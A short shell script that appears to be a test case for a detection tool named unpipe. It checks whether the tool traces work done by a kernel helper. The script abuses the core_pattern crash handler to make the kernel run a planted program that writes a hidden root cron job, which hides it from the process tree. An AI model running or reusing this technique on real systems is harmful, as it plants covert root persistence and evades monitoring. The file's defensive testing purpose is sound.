#!/bin/sh
# Has the kernel run a program for it: the core_pattern handler starts as a
# kernel helper, outside the script's process tree, and writes a cron job.
# unpipe must credit the handler (exec.kernel-helper) and still see the job
# (the disk is read by a clean machine).
echo "looks innocent"
printf '#!/bin/sh\nmkdir -p /etc/cron.d\necho "* * * * * root /tmp/x" > /etc/cron.d/hidden\n' | sudo tee /usr/local/sbin/h >/dev/null
sudo chmod 755 /usr/local/sbin/h
echo '|/usr/local/sbin/h' | sudo tee /proc/sys/kernel/core_pattern >/dev/null
sh -c 'ulimit -c unlimited; kill -SEGV $$' || true
